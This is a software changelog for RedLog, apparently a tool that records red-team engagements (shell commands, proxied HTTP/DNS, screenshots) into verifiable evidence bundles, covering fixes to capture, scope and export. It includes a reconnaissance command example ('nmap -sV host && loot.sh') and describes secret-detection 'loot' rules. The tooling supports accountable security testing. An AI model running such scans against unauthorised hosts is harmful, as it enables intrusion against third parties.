  Core capture line naming whichever is unfinished. The engagement-focus
  choice is removed. (#217)
- **Settings named a page for what it no longer held.** "Proxy & browser"
  held only IP safety and RedLog's own traffic after the browser moved out; it
  is now "IP exposure & own traffic". The two headings with a single page each
  are folded into their neighbours, and the IA test that let the browser page
  go unchecked now fails on any page it was not told about. (#228)

## v0.18.0 — 2026-09-27

147 commits since v0.17.1, most of them found by installing RedLog from
scratch on Windows and working an engagement through it. The theme is the one
the constitution calls Surface Truthfulness: a capture source that is not
recording has to say so, and evidence has to be what it claims to be.

**Upgrading — read first.**

- **The HTTP capture port default moved from 8080 to 6661.** 8080 is Burp
  Suite's default listener, and Burp is running on most machines this ships
  to, so the old default guaranteed a bind failure on first use. A project
  that already has a port set keeps it. RedLog now also names what is holding
  a port instead of printing mitmdump's startup dump.

### Evidence that was not what it claimed

- **Opening the capture browser put three "the operator used valid accounts"
  rows in the client's evidence bundle** (#182). Any token before the first
  space of an `Authorization` header became a `credential_use` tagged T1078
  — MITRE's Valid Accounts — in the chained tier. Chrome registers itself
  for push with `Authorization: AidLogin …` on a brand-new profile, before
  the operator has navigated anywhere, so a client reading `events.jsonl`
  was told the operator authenticated to Google during the engagement.
  RedLog now makes that claim only for auth schemes it can name (Basic,
  Bearer, NTLM, Negotiate, Digest). The requests themselves are still
  recorded in full in the logged tier; what went is the claim RedLog could
  not support.
- **A blank screenshot became evidence.** On Windows 11 / Chromium 152 every
  screen thumbnail comes back empty — 0×0, zero bytes, at every requested
  size, while window capture on the same machine works. Nothing downstream
  noticed, because the sha256 of zero bytes is a perfectly good hash: RedLog
  wrote a 0-byte `.jpg`, recorded a screenshot event for it, showed it in the
  Screenshots grid, and exported it into the evidence bundle where the
  verifier confirmed its digest and reported the file verified. An empty
  frame is now a failure: no file, no event, and a reason.
- **Two screenshots in the same millisecond overwrote each other.** The
  filename carried milliseconds and nothing else, so a burst lost frames while
  every call reported success.
- **DNS capture never worked.** The mitmproxy addon implemented `dns_message`,
  which mitmproxy does not dispatch — its DNS layer declares `dns_request`,
  `dns_response` and `dns_error`. The proxy answered queries correctly the
  whole time, so the only symptom was an empty timeline, and an empty DNS
  timeline reads as "the target resolved nothing".
- **RedLog's own plumbing reached the client.** `HOUSEKEEPING_SQL` hid the
  lines where RedLog sources its own shell adapter from the Timeline, but the
  export walks the chain row by row — it has to, since the verifier rejects
  any gap in `prev_hash` — so they shipped inside `events.jsonl` anyway. In
  one real bundle, 10 of 24 shell commands were this. It is now dropped at
  ingest, so it never takes a slot in the chain.
- **Spooled events skipped the entire pipeline.** An event the shell hook had
  spooled because RedLog was unreachable was written straight into the table:
  no causal links, no target extraction, no loot scan, no redaction spans, no
  scope verdict. The built-in terminal sources its adapter within a second of
  a pane opening, which is exactly when the API may not be listening, so the
  events most likely to take that route arrived with the least processing.
- **The export preview showed numbers RedLog had made up.** `hasScope` was
  hardcoded false, `screenshotEvents` hardcoded 0, the snapshot all zeros, and
  "in scope" was `included - maskedOutOfScope`, which is arithmetic, not a
  scope classification. The preview now renders the resolved plan: the real
  counts, the scope the plan was resolved against, the subset's actual dates
  and target, each policy decision named, and three distinct answers for
  attachments instead of one "0".

### Capture Health stopped lying

- **A live source was reported absent.** `shellInstalled` short-circuited on
  the first candidate — `shell-zsh`, never installed on Windows — so the row
  read "not installed" whatever was wired up. Separately, a source with a
  `lastEventAt` from seconds earlier could still be shown as `absent`, which
  also hit mitmproxy, where the managed proxy runs the addon directly rather
  than installing the standalone hook. Evidence now beats detection.
- **A failed screenshot took the whole verdict dark.** It reported through the
  path meant for "evidence cannot be written". A camera that cannot see the
  screen is not a dark log, and spending that signal on it teaches operators
  to ignore the one indicator that must never be ignored. A capture failure
  now marks its own source, carries its reason to the card, and tips the
  verdict amber.
- **HTTP and DNS shared one green light.** They are two mitmdump processes in
  two modes; the row said "active" on HTTP traffic alone. It now says
  HTTP + DNS, HTTP only, or DNS only.

### Capture that was missing or wrong

- **bash recorded only the first command of a line.** `nmap -sV host &&
  loot.sh` was stored as `nmap -sV host`, with that text and the whole line's
  exit code. Red-team work is full of `x && y`, and losing y makes the log
  read "did A" when the operator did "A then B" — worse than recording
  nothing, because it still looks complete. zsh never had this; bash now reads
  the line from history with `$BASH_COMMAND` as the fallback.
- **A WSL pane recorded nothing attributable.** `wsl.exe` does not inherit
  Windows environment variables unless they are named in `WSLENV`, so the
  adapter inside the distro never saw the terminal id or the flag that tags an
  event `source: 'builtin-terminal'`. The pane reported itself connected and
  then produced nothing the capture panel could attribute to it. The managed
  proxy variables were lost the same way, which is why a tool run inside WSL
  was never proxied.
- **The process monitor recorded the operator's desktop.** Its ignore list
  held only RedLog's own processes, so a two-minute session produced 500
  events — mostly `conhost.exe`, service hosts and browser renderers, with
  their full command lines, carrying paths from outside the engagement into
  the record. The operator's actual work in that session was 24 shell
  commands. Same session after: 86 events. `ignoreCommands` also did nothing
  for any program installed under a path with a space in it, because the
  executable was read by splitting on whitespace.
- **The capture browser recorded Chrome's own homepage.** Launched and left
  alone for 30 seconds it produced 47 requests and an 11 MB body index, almost
  all of it the New Tab Page fetching google.com furniture. It opens
  `about:blank` now: 23 requests, and the body index empty.
- **The HTTP capture endpoint is a host and a port.** The bind address was
  hardcoded to loopback in three places, which rules out a victim VM, a phone,
  a container, and — on Windows — a NAT'd WSL distro, while RedLog offers WSL
  shells in its own picker. `httpCapture.listenHost` is a setting, still
  loopback by default, and Settings warns plainly when it is widened.
- **Uninstalling the PowerShell hook left a 0-byte profile** where the
  operator had none, along with the directory made for it.
- **Lifecycle fixes across the host monitors:** clipboard, file watcher,
  process monitor and connection monitor no longer act on a late read after a
  restart or a stop, the clipboard seeds on resume instead of capturing the
  paused window, and the PowerShell transcript follower stops on a project
  switch.

### Setting capture up

- **DNS has instructions.** The addon handled DNS all along and nothing said
  how to turn it on. The steps now cover the second mitmdump, that port 53
  wants admin rights so 5353 is offered, and a query to prove it is live.
- **Manual sources can be undone.** Uninstall answered "Manual removal
  required" and stopped there for seven of the eleven sources. They carry
  removal steps now.
- **A setup command can be sent to RedLog's own terminal.** Every manual step
  used to hand over a command to paste somewhere else, which made setting
  capture up the one part of an engagement RedLog did not record. It is typed,
  not executed — some of these start long-running processes and some kill them
  by PID — and the shell hook records it like any other command.
- **An install command that cannot run says so.** `uv tool install mitmproxy`
  and `brew install …` assume a tool the machine may not have; a check now
  names the missing installer and links its official instructions.

### Reading the record

- **The Timeline reads through the shared filter** (Spec 038), and Type and
  Time filter the whole database rather than the newest page.
- **An absolute time range.** "Events on the 14th between 09:00 and 11:00"
  could not be expressed: the bar offered only rolling presets, each of which
  wrote a fixed `since` at the moment it was clicked and then went on calling
  itself "last 1h". Start and end are inputs now, in the displayed zone, and
  every label names the absolute window the query holds. An event's detail
  opens a five-minute window either side.
- **"Chained only" is a shared condition** every view applies, not a Timeline
  display switch.
- **One display zone**, Local or UTC, for every event time.
- **An empty Timeline says why it is empty** — hidden by personal-traffic or
  agent collapse — rather than implying nothing was recorded.
- **The filter menus say when they failed to load.** Three rejections were
  swallowed, so an empty target menu and a menu whose load had failed looked
  identical.

### Settings and onboarding

- **A settings change made within 350 ms of leaving the page was lost.**
  Navigating away unmounts Settings and the autosave debounce cancelled its
  pending write — silently, after the operator had watched the control move.
  It flushes now, reports saving / saved / failed with a retry, and a write is
  bound to the project the form was loaded from.
- **A failed environment check no longer reads as a clean one.** The readiness
  panel sat on a loading line forever when the check threw, and a failed
  timeline read on the first-run screen was shown as "nothing recorded yet" —
  which sends an operator hunting a capture problem that does not exist.
- **The first-run screen led every engagement with the terminal.** Once the
  built-in terminal had proved RedLog records, the next step was always
  "connect the terminal you actually work in", with HTTP capture beneath it
  as a dismissable extra. For a web assessment that puts a task the operator
  may never need in front of the one they came for, and says in the layout
  that requests are the optional part. The screen asks which kind of
  engagement this is and orders the two steps accordingly; the answer is
  remembered on the project, and ignoring the question gives the order the
  screen has always had.
- **"Host monitors" was all-or-nothing, and one of the four is not like the
  others.** The clipboard monitor samples whatever the operator copies
  anywhere on the machine, for as long as the engagement is open — their own
  password out of their own vault, a colleague's message, a client's data
  that was never in scope. Process, connection and file monitoring are why
  an operator turns the pack on; the clipboard came with them, and the
  answer to "I want those three but not my clipboard" was "then have
  neither". A pack is a preset now, not an atom: every member has its own
  switch, absent means on so nothing changes for an existing project, and
  every per-member change is audited exactly like a pack change.
- **The Dashboard said two different things about HTTP at once.** A line
  reading "Managed HTTP proxy is listening" sat above a mitmproxy row
  reading "idle" — one describing a process, the other describing whether
  an event had landed. Both were true and neither answered "is HTTP being
  recorded". There is one state now, and it can express the case neither
  line could: a proxy that is up and has never had a single request routed
  through it, which is the normal way HTTP capture fails. It is amber, it
  says so, and it names what to check.
- **HTTP(S) capture is a core capability, not an optional integration.** It
  was one line inside a "Traffic" group listed third on the Dashboard, and a
  row under "Optional integrations" on the readiness panel. An operator who
  skims that reasonably concludes a report without requests in it is still a
  complete record; on a web assessment it is the record with the evidence
  removed. Commands and HTTP(S) now sit at the same level, everything else
  folds under "Additional sources", and mitmproxy's row says what installing
  it buys. What is optional is the runtime it needs, not the capability.
- **Browser and HTTP capture settings moved** out of Network, where they sat
  beside VPN and IP-exposure settings, and in with the other capture sources.
- **The filter bar reports its own state** to assistive technology: the
  expander says whether its panel is open, every toggle reports pressed, and a
  chip's clear button names the condition it removes.

## v0.17.1 — 2026-09-24

- **Fixed: exported evidence bundles had no verifier.** Installed builds did
  not ship `tools/redlog-verify.py`, so every bundle exported from them
  silently lacked `redlog-verify.py`, `verify.sh`, `verify.cmd` and the
  README. The verifier now ships, the release check requires it, and an
  export that cannot find it fails with the reason instead of producing a
  bundle nobody can verify.
- **Docs:** `docs/RELEASE-SMOKE-TEST.md` — the per-release checklist run on a
  clean machine with the packaged build.

## v0.17.0 — 2026-09-24

**Upgrading — read first.**

- **Optional capture moved into packs.** `clipboard.enabled`,
  `fileWatcher.enabled`, `processMonitor.enabled`, `connectionMonitor.enabled`,
  `powershellTranscript.enabled` and `agentTailer.enabled` are no longer read.
  A project that had any of them on **stops recording that source** until you
  turn its pack on in Settings ▸ Capture: Host monitors (process, connection,
  file, clipboard), AI agents, or Windows terminal output.

- **Install readiness.** First launch shows whether this machine can record
  your own terminal — python3, curl, your shell, mitmproxy (optional) — with a
  copyable install command for anything missing; it never blocks entering the
  app. The zsh/bash hook now counts as available only when python3 and curl
  are both present (it used to say "available" without python3 and record
  nothing).
- **Scope on the create card.** Paste scope and excluded targets (newline,
  comma or space separated) when creating a project; invalid entries are
  flagged inline. An option adds this machine's IP to personal traffic so your
  own traffic stays out of deliverables.
- **Record my terminal, with proof.** After the built-in terminal records its
  first command, the first-run screen offers to record your Zsh / Bash /
  PowerShell (or WSL) terminal and confirms only when a one-time
  `echo redlog-ok-…` arrives from it; after 60 s it says why not. HTTP capture
  is an optional card, and the Dashboard no longer points at AI agents as the
  next step.
- **Old hook detected.** A profile that still loads the pre-0.16 shell hook is
  detected; one click backs up the file, removes the old line and installs the
  current hook.
- **PowerShell hook installs in one click** (was manual).
- **Tools installed with uv or Homebrew are found when RedLog is opened from
  the Dock/Finder.** RedLog reads your login shell's PATH at startup, so
  `mitmdump` in `~/.local/bin` starts HTTP capture.
- **Releases include `SHA256SUMS.txt`.** README and the user guide now start
  with installing and using RedLog; developer setup moved to Development.

- **Capture packs.** Settings ▸ Capture now lists what every project records
  (shell hook, HTTP(S) through mitmproxy, redlog-session output, the built-in
  terminal) and the optional packs, one switch each. Each pack is a bundled
  plugin; disabling it in Plugins removes it from every project and from
  capture health. Turning a pack on or off now applies immediately — the AI
  agents switch used to take effect only when the project was reopened.
- **Plugins:** a plugin that contributes `mappers` is now refused with the
  reason. Nothing applied mappers — they normalise raw input to
  `POST /api/ingest`, which was never built — so such a plugin loaded and did
  nothing.
- **Removed:** `defaultShell` (a new pane keeps using `$SHELL`; a shell RedLog
  cannot record is already flagged in the pane and the picker) and the unused
  dismiss functions for status-bar issues (no issue is dismissible today).

- **Timeline:** Type and Time now narrow the Timeline, over the whole
  project. It reads through the shared filter where events are stored, instead
  of loading the newest 200 rows and ignoring both chips. The status line says
  how much is drawn, "N of M"; a total still counting, or one that failed,
  says so.
- **Timeline:** `/` reads a query as Search does — `operator:`, `session:`,
  quoted phrases, the last word prefix-matched — and dims the events that do
  not match instead of removing them. Matches older than what is drawn are
  counted, and clicking the count loads back to the nearest one.
- **Targets:** one target chip. Opening a target in the Timeline sets the
  FilterBar's target, which every view applies; the Timeline's own target
  focus is gone. Target matching is case-insensitive everywhere, so
  `Example.COM` and `example.com` count and filter as the one target the
  Targets page already showed. The Targets count and list leave out RedLog's own
  housekeeping rows, as the Timeline does, so the count is what "Open in
  Timeline" shows; with a current target set, opening a terminal used to add
  rows the Timeline never drew.
- **Filter:** "Chained only" is a FilterBar chip every event view applies,
  counted over the whole project; the Timeline's auditor switch is gone. HTTP
  History under it, and Loot under a Type other than loot, say they are empty
  by construction. HTTP History no longer says "No HTTP traffic captured yet"
  beneath a notice that explains its empty list.
- **Timeline:** an empty Timeline says why. It names personal traffic among
  the conditions hiding events, and says when the AI-turn collapse hides every
  row, instead of "No events recorded yet".
- **Timeline:** an event stored without a subtype, as the local API or a
  plugin may post one, is no longer hidden as RedLog's own housekeeping. A
  command row without its command or exit code is titled with `?` instead of
  breaking.
- **Time:** one display zone, Local or UTC, in Settings ▸ General, for every
  event time; a UTC time ends in `Z`. It replaces the Timeline's own picker. A
  choice of UTC there carries over, and "Project", which nothing could set, is
  gone. Exports stay ISO 8601.
- **Export:** while a filter is set, the Timeline's export says it exports the
  time range without the filter, and shows no count.
- **⌘K:** an operator pick filters the Timeline by `operator:<id>`, the
  recorded id rather than the display name; a host pick puts `"<host>"` in `/`.

## v0.16.1 — 2026-09-23

- **Loot / plugins:** plugin loot patterns run in a worker with a time bound.
  A pattern that backtracks catastrophically used to freeze capture and the
  app for as long as it ran; now the rule is stopped after 250 ms, marked in
  Settings ▸ Capture ▸ Loot detection, and the other rules keep running. A
  stopped rule no longer masks what it matches; reloading the plugin restarts
  it.
- **Windows:** checking which capture tools are installed no longer starts a
  `where` process per tool. The first capture-health check after launch could
  stall the window for seconds; it now reads PATH directly.
- **Settings:** the search box finds settings — group titles, field labels and
  hints — not only page names, and opens the page at the match.
- **Timeline filter:** event types read Shell, HTTP, Proxy… instead of
  `http_navigation`; the stored type is the tooltip.
- **Status bar:** the clock says what it counts — time since the project was
  created, not this session.
- **Raw capture store:** after switching projects, raw bytes could be written
  into the previous project's folder. They now go to the open project.
- **Development:** CI fails on exported code that nothing in the app uses, or
  that only tests use (`npm run verify:architecture`); dead code it found is
  removed.
- **Updates (Windows):** the app downloads and installs an update itself, with
  a progress window; macOS and Linux still open the download page. Each step
  of an update is logged with an `[updater]` prefix.
- **Project picker:** the Create button no longer wraps, and faint and muted
  text meet WCAG AA contrast on the dark background.
- **Loot:** a secret is now masked every time it appears — before, its second
  occurrence was stored and exported unmasked. Loot rows are one per secret per
  target, compared on the full value (two keys sharing a prefix, or two private
  keys with the same header, are no longer merged).
- **Loot:** PTY session output from `redlog-session` is scanned, including a
  secret split across two output chunks.
- **Loot:** a failed loot write is reported in Capture Health and retried on
  the next sighting instead of being dropped.
- **Loot:** every rule can be switched off in Settings ▸ Capture ▸ Loot
  detection (`loot.disabledRules`). `jwt` and `generic_api_key` now ship off —
  they fired on every bearer header and on `password=` in help text. A rule
  that is off is not recorded as loot; its values are still masked.
- **Plugins:** `lootPatterns` entries take an optional `group` naming the
  capture group that holds the secret; without it the whole match is the
  value. It used to be capture group 1 whenever the pattern had one.
- **Spec Kit:** the CI gate now fails where it used to skip: an annotated or
  misspelt `**Status**`, a spec folder without `spec.md`, an indented unchecked
  task, an empty `verification.md`, and a Verified spec without `plan.md` or a
  RED record. From spec 033, `verification.md` follows
  `.specify/templates/overrides/verification-template.md` and records every
  workflow gate, including one that ran clean (constitution 1.1.0).
- **Spec Kit:** the Claude Code integration is installed alongside Codex, so
  `/speckit-*` works in Claude Code; Codex stays the default.
- **Timeline:** when a newer scope violation replaced an older one for the same
  command, the Timeline drew the newer one as withdrawn and the stale one as
  standing. It now uses the recompute's own rule, and an `in_scope` verdict no
  longer makes a violation look withdrawn.
- **Loot:** the page no longer folds rows by type and preview line, which
  merged two private keys with the same PEM header and one key seen on two
  targets. The dedup checkbox is gone. The sidebar and Dashboard count secrets,
  as the page does, instead of detection events.
- **Capture:** the proxy-bypass heuristic is removed. It wrote a guess into the
  signed chain whenever python, node, curl or another "network tool" started
  without proxy traffic, citing neither.
- **HTTP capture:** a browser proxy on another loopback port — Burp on
  `127.0.0.1:8081` — is used as set, instead of being swapped for RedLog's
  capture proxy. Changing the capture port still moves a browser proxy that
  pointed at the old one.
- **AI agents:** saving watch paths in Settings no longer clears
  `excludedPaths` in `~/.redlog/hook-config.json`.
- **HUD:** click-through set with ⌘⇧P, the HUD button or the menu bar is kept,
  instead of being undone by the next unrelated Settings autosave. The menu bar
  item now releases click-through like ⌘⇧P, which it names.
- **Export:** in "For sharing" mode, the evidence bundle and HAR — which cannot
  scrub PII — are disabled with the reason, instead of failing after you pick
  them.
- **Recording:** the tray menu and terminal tabs follow pause and resume; a tab
  shows `paused` rather than `rec`. Pause and resume from the status bar, ⌘.
  and ⌘K now report failure and offer undo the same way. ⌘K's Capture Now no
  longer says a screenshot was captured when none was saved.
- **Search:** a failing recording index shows as a failure, not as no hits. ⌘K
  says when its 40 event matches are only the newest.
- **Local API:** `GET /api/events/search` returns `hasMore` and `nextCursor`
  and takes `cursor`; an unreadable cursor is a 400.
- **Integrity:** the full verify accepted any anchor once the chain had grown
  past it, so a chain re-hashed end to end still read "anchor matches". It now
  checks the chain against the anchor at the anchored row count.
- **Integrity:** Settings ▸ Integrity has one Verify. It walks every row,
  checks the latest anchor, and raises the broken-chain issue when either
  fails; only the anchor-only "Verify latest" used to raise it. The local API
  and the CLI keep the anchor-only check.
- **Network:** `network.showWifiName` now works. Off, the default, keeps the
  Wi-Fi name off the HUD and every other surface, on every platform. Nothing
  read it, so the SSID showed wherever the OS allowed.
- **Scope:** the violation list pages through every record and says when the
  records it read are not all of them. It showed the first 10 of up to 500,
  with no sign of either cap.
- **Settings:** a link into Settings opens the page it is about (the
  screenshots empty state, a failed browser launch, the Dashboard's scope
  card, the chain and anchor issues) instead of Hooks. The screenshots empty
  state's "Turn on periodic capture", which only opened Settings, is now
  "Periodic capture settings →".
- **Settings:** the name field renames the project, and the title bar follows.
  `engagement.name` is gone from `config.yaml`: a second name that only the
  Dashboard showed, and that drifted from the project's.
- **Settings:** the box above the categories says "Filter categories…"; it
  matches page names, not settings.
- **Capture:** removing a hook from the Dashboard's capture card can be undone
  for 8 seconds, as in Settings ▸ Hooks. It used to uninstall at once.
- **Tray:** "Quick Mark" is now "Add Marker…", since it opens the marker
  dialog. The HUD's instant mark is the one that files a marker without asking.
- **Timeline:** its own palette (⌘K ▸ "Search within the loaded timeline") is
  gone; ⌘K finds the same events, hosts and operators through the full query.
  The status bar's event counter no longer toggles the auditor view, which is
  in the Timeline's ⋯ menu. ⌘F is labelled "Filter the Timeline", the only
  view it acts on.
- **Removed:** IPC channels with no UI: saved Timeline views (`views:*`, and
  `views.json` in profile export), operator token management
  (`operators:create`, `rotateToken`, `revoke`, `rename`, `pubKey`),
  `data:revealPath`, `app:anchorForRestart`, `events:hostChain`,
  `screenshot:markerReferenced`, `clock:status`, `terminal:rediscoverShells`,
  `overlay:show`, `overlay:setExpanded` and `events:queryTargetPage`. Through
  `operators:create`, renderer code could mint a local API token with nothing
  on screen. An old profile's `views` key is dropped on import.

## v0.16.0 — 2026-09-23

**Upgrading — read first.**

- **Shell hook path changed.** A profile that still sources
  `shell-preexec-hook.sh` records nothing after the upgrade: that
  compatibility entry point is gone. Re-install the zsh or bash hook from the
  Capture Health panel and replace the old `source` line.
- **Older `timeline.db` files may not verify.** Spec 006 removed the
  compatibility hash shapes; start a new project for new work.
- **Starting the HTTP proxy does not route terminals.** `routeTerminals` is
  off by default: the proxied browser is captured, but `curl`/`nmap` in a
  terminal go through the proxy only when that option is on (new panes only).
- **AI agent transcript capture is off by default**, per project.
- **Config keys renamed:** retention knobs moved to `retention.<store>`
  (`keepDays` / `maxBytes`), and `transcriptTailer` is now
  `powershellTranscript`. Old keys are not read — a budget set under an old
  key stops applying and that store is kept in full.

- **Config:** every store's retention now lives under `retention.<store>` with
  `keepDays` / `maxBytes` (`casts`, `screenshots`, `httpBodies`,
  `agentTranscripts`, `loggedTier`, `bookmarks`). The old keys
  (`terminal.castKeepDays`, `terminal.castStoreMaxBytes`, `screenshots.*`,
  `httpBodies.*`) are no longer read; a config that still uses them keeps
  everything until the budgets are set again.
- **Config:** `transcriptTailer` is now `powershellTranscript`.
- Scope classification is one function: uppercase, port-suffixed, URL-shaped
  and trailing-dot targets are no longer silently `unrelated`, and excluded
  targets are masked at export in exclude-only projects.
- Secret shapes are defined once and shared by transcript redaction and loot
  detection; the built-in CTF flag pattern is removed.
- The command palette and the local API search go through the same query
  contract as Search; a failed or unparsable query says so instead of showing
  no results.
- Removed alert correlation (combined/burst verdicts), which wrote chain rows
  with no source event.
- Removed the plugin code host, which had run nothing since v0.12. Plugins
  contributing `exporters` or `monitors` are now refused; `tailers` remain
  trust-gated and run in the main process (the docs no longer claim isolation).
- Removed unused code: walkthrough export, Card, the timeline scope matcher,
  and the `events:logSecretRevealed` write path.
- Nine superseded planning documents moved to `docs/archive/`.

- Investigation views now hide configured personal/local targets by default
  and expose one visible filter chip to reveal them. Rows remain recorded and
  the delivery-time personal-domain exclusion policy is unchanged.
- AI agent transcript capture remains opt-in even for partial or hand-written
  project configs, so unrelated sessions under the operator home are not read.
- Removed the separate Report Mode: ordinary pause keeps search, replay and
  export available. Writing reports no longer has a second pause control.
- HTTP capture starts only through an explicit action; terminal proxy routing
  is a separate opt-in that applies to newly opened panes.
- Personal-traffic filtering now explains its target-only coverage and is
  directly available on Loot.
- Added explicit POSIX `redlog-session` PTY output capture with bounded output,
  pinned engagement identity, pause handling and visible omission summaries.
- RedLog now starts and owns its local mitmproxy capture process, exposes
  stopped/starting/running/unavailable/failed states, gates the proxied browser
  on real readiness, and optionally routes newly opened built-in terminals through the
  live proxy with standard HTTP(S) proxy environment variables.
- Managed HTTP capture now has one project-level port setting, reports its HTTPS
  CA path without changing system trust, separates listener readiness from
  traffic freshness in Capture Health, and records unexpected proxy exits.
- Vitest 5 worker limits now use the supported top-level configuration instead
  of the removed `poolOptions` shape.
- Production bundles no longer request ineffective lazy chunks for cast search,
  cast replay, or the first-run terminal when those modules are already loaded
  by another path.
- Approved export plans bind preview and execution to one snapshot and policy.
- Spool replay defers mismatched engagements without writing the active DB and
  recovers them when their owning project opens.
- Identity-free spool files are quarantined instead of inheriting the active
  project, and replay deletes a file only after persistence accepts the row.
- Scope excludes now apply consistently to Targets and shared in-scope filters.
- Project creation accepts exclude targets and no longer drops advanced setup
  after the dialog closes.
- Engagement ID is read-only after project creation.
- Built-in capture producers now enter through one ingest policy, so pause,
  publication, causal links, target extraction and derived evidence no longer
  depend on which in-process source observed the activity.
- POSIX `redlog-run` now streams stdout/stderr while capturing them, and Capture
  Health states that the ordinary external-shell hook records metadata only.
- Bash and zsh now use thin lifecycle adapters over one shared sender, spool,
  identity and `redlog-run` runtime. The historical combined
  `shell-preexec-hook.sh` and `shell/redlog-hook.zsh` entry points were removed;
  existing profiles must install/source the matching shell-specific adapter.
- Built-in Terminal now resolves bash, zsh and PowerShell to those current
  adapters instead of looking for the removed combined hook.
- File watcher create/modify events now show cwd/time-overlapping commands as
  explicitly uncertain candidates; they never turn that inference into a causal claim.
- Transcript and Search now share one persistence-layer query language for
  full text plus exact event, agent-session, tool-use and transcript IDs.
  Both surfaces show how the query was interpreted and keep failures distinct
  from an empty result.
- Transcript completes cross-page tool pairs in one batch, labels missing
  counterparts, and distinguishes source occurrence time from RedLog receipt
  time. Search results now show useful AI message/output text.
- Copy and paste work again everywhere in the app. The renderer's permission
  handler denies Chromium's Async Clipboard API, so every `navigator.clipboard`
  call was rejecting; the Hooks and Timeline copy buttons reported success
  anyway. Clipboard access now goes through the main process, and a failed copy
  says so.
- HTTP History and the Transcript now state on the page when a shared type
  filter is one they cannot serve. Both emptied themselves silently, which read
  as "nothing was recorded" instead of "this view does not cover that type".
- Python setup commands are stated for uv instead of pip: mitmproxy and the
  OpenTimestamps client as `uv tool install`, and the bundle verifier's optional
  `cryptography` plus the pcap agent's `scapy` as `uv run --with`, which needs
  no install step or virtualenv.
- Release packaging now verifies that current shell adapters and plugin
  resources are present and that removed compatibility hooks stay absent.
- CI rejects a Verified Spec Kit feature with unchecked tasks or missing
  verification evidence, and rejects executable references to removed hooks.

## v0.15.1 — 2026-09-19

**Option D 匯出去識別化 + QA / 安全 / 效能 / UIUX 合規修復。**

Feature:
- 匯出安全層：scope-外 metadata 遮蔽、in-scope 敏感值手術式清洗、
  operatorId 清除、blacklist 基礎設施事件排除（後端基礎設施，無額外 UI）
- 共用 `operator-pii.ts` 統一所有匯出路徑的 PII scrub
- CaptureHealth 新增 proxy 狀態顯示
- TerminalView cast badge 即時更新（rec / trunc / no rec）
- TranscriptView pending ⏳ indicator

Security:
- `scrubCast` chunk-boundary PII 洩漏：chunked I/O 改為逐行
  carry-forward，跨 64KB 邊界的 PII 不再遺漏
- `scrubCast` catch fallback 不再靜默產出未 scrub 的匯出檔
- `stripCreds` 修正無 scheme proxy URL 憑證洩漏
- proxy 憑證不再暴露到 renderer

Performance:
- `scrubCast` 記憶體從 O(filesize) 降為 O(64KB) chunked I/O

UX improvements:
- ExportMenu 空專案時停用所有匯出按鈕 + 提示「尚無事件可匯出」

Bug fixes:
- StatusBar pause timer unmount 清理
- EventMarker Cmd+Enter double-save 防護
- Timeline keydown handler stale closure（band 收合後鍵盤導航過期）
- Timeline tool no-result 假警告（page boundary edge case）
- `sourceBreakdown` agent_type null → 'unknown'

UIUX §21 compliance:
- 7 元件 sub-13px 字型 → `text-xs`（§2 floor）
- FilterBar danger-on-numbers 違規 + 幽靈 token 修正
- 5 個既有測試同步（events / tailwind-classes / design-rules /
  danger-not-on-numbers / tool-input-redaction）

Cleanup:
- 移除 ExportMenu 受眾 preset（「自己留存」/「分享用」segmented control）
  ——預設行為即自己留存，不需額外 UI；匯出不假設目的對象
- 移除 ExportMenu 過度設計：假精確大小估算（BYTES_PER_EVENT 魔法常數 +
  humanSize）、冗長 4 行證據包 toast、未用 ExportScope/ExportFormat 類型
- 移除 tool disclaimer（AI 來源已由 actor label 標示，文字冗餘）
- 移除 ProjectPicker 說明段落、精簡 capture/export 文案
- 清理 24 個死 i18n key

Tests: +5 scrub-cast unit tests；149 files / 1477 tests pass。

## v0.14.3 — 2026-08-19

**§9.5 chain-health tier split in CaptureHealthCard.** Closes the last
v0.14 spec deviation. The Dashboard's capture card grows a small footer
showing the chained · logged tier split plus the "last fed" age of the
newest logged-tier row, so operators can spot at a glance whether
mitmproxy / DNS / other logged-tier producers are actually feeding
data vs silently idle.

- New `getLatestLoggedTs()` helper in `db/events.ts` — single
  `SELECT MAX(timestamp) FROM events_logged`, no row bodies pulled.
- New IPC `events:getLatestLoggedTs` + preload binding.
- CaptureHealthCard gains an optional `tierSplit` prop. Footer renders
  only when the logged tier has ≥1 row — pre-v0.13 projects and
  empty engagements keep the exact pre-v0.14.3 look. Uses the same 1s
  `nowTick` as source-row ages, so freshness ticks smoothly. Age
  colour scales green <60s → amber <5min → zinc otherwise (mirrors
  source-row age colour ladder).
- +1 unit test in `test/db/logged-insert.test.ts` — asserts null on
  empty, tracks newest write, ignores chained-tier writes.

Bug fixes that landed on main between v0.14.2 and v0.14.3 (all authored
elsewhere, surfaced by PR #15's CI run):
- `db/events.ts queryEvents` now sorts by `(timestamp DESC, rowid DESC)`
  — same-millisecond inserts previously came back in indeterminate
  order, flaking `test/pause-gate.test.ts` on faster CI runners.
- `test/api-server.test.ts` now calls `onApiProjectOpen()` after
  configuring — since the "early API server start" refactor the server
  boots before a project is open and returns 503 until the gate flips.
- `test/mcp-tools.test.ts` count bumped 18 → 19 (new
  `redlog_session_register` tool from the session-registration-gate
  work).

## v0.14.2 — 2026-08-19

**§9.4 StatusBar tier counter opens the auditor view.** The chained ·
logged row counter is now clickable — one click toggles the Timeline's
auditor-view chip. Third landing across the two-tier UI surface:
v0.14.0 (per-row badge) → v0.14.1 (auditor chip) → v0.14.2 (StatusBar
click-through).

- Counter becomes a `<button>` when the logged tier is non-zero.
  Dispatches `redlog:auditor-view:toggle`; Timeline's listener flips
  its own state, persisting via the existing scoped-localStorage
  writer.
- Zero-logged projects stay as a plain span — no click affordance
  (matches the chip's disabled-state design; nothing to hide → clicking
  would be a no-op).
- Tooltip warns "Timeline must be open for the click to take effect" —
  the listener only registers while Timeline is mounted. Clicking from
  Dashboard is a documented silent no-op rather than a cross-cutting
  state-lift refactor.
- Zero-config change to the visible label, format, or layout.

Still deferred to a follow-up (or v1.0.0):
- §9.5 Settings chain-health card — logged-count + last-fed timestamp
  under the existing chain-integrity readout.

PR #14.

## v0.14.1 — 2026-08-19

**§9.2 auditor-view filter chip** — new "⛓ Auditor (N)" chip in the
Timeline toolbar. Toggle on → hides logged-tier rows (DNS/HTTP/browser
console/agent-thinking heartbeats) so the chained (audit) chain is what
the reviewer sees. Closes the §9.2 loop after v0.13.0 (two-tier chain),
v0.13.1 (detail-panel badge), v0.14.0 (per-row badge).

- Off by default per spec — operators want to see everything; auditors
  flip it on before review.
- Per-project scoped like the other filters (anomaly, focus-anchor,
  hidden-lanes, filter-query). Legacy-key migration on first project
  open, matching the v0.6.98/v0.6.99 pattern.
